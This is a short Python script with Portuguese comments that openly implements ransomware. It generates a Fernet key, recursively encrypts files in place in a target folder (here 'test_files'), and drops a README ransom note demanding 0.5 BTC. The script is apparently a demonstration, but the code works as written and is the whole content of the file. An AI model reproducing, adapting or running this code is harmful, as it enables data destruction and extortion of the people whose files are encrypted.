from cryptography.fernet import Fernet
import os

#1. Gerar uma chave de criptografia
def generate_key():
    key = Fernet.generate_key()
    with open("secret.key", "wb") as key_file:
        key_file.write(key)

#2. Carregar a chave de criptografia
def load_key():
    with open("secret.key", "rb") as f:
        return f.read()

#3. Criptografar um arquivo
def encrypt_file(file_path, key):
    fernet = Fernet(key)
    with open(file_path, "rb") as file:
        original = file.read()
    encrypted = fernet.encrypt(original)
    with open(file_path, "wb") as encrypted_file:
        encrypted_file.write(encrypted)

#4. Encontrar e criptografar arquivos
def find_files(directory):
    list_of_files = []
    for root, _, files in os.walk(directory):
        for file in files:
            path = os.path.join(root, file)
            if file != "ransomware.py" and not file.endswith((".key", ".py")):
                list_of_files.append(path)
    return list_of_files

#5. Mensagem de resgate
def ransom_message():
    with open("README.txt", "w") as f:
        f.write("Seus arquivos foram criptografados!\nEnvie 0.5 BTC para o este endereço para obter a chave de descriptografia.")

#6. Função principal
def main():
    generate_key()
    key = load_key()
    files = find_files("test_files")
    for file in files:
        encrypt_file(file, key)
    ransom_message()
    print("Arquivos criptografados!")

if __name__ == "__main__":
    main()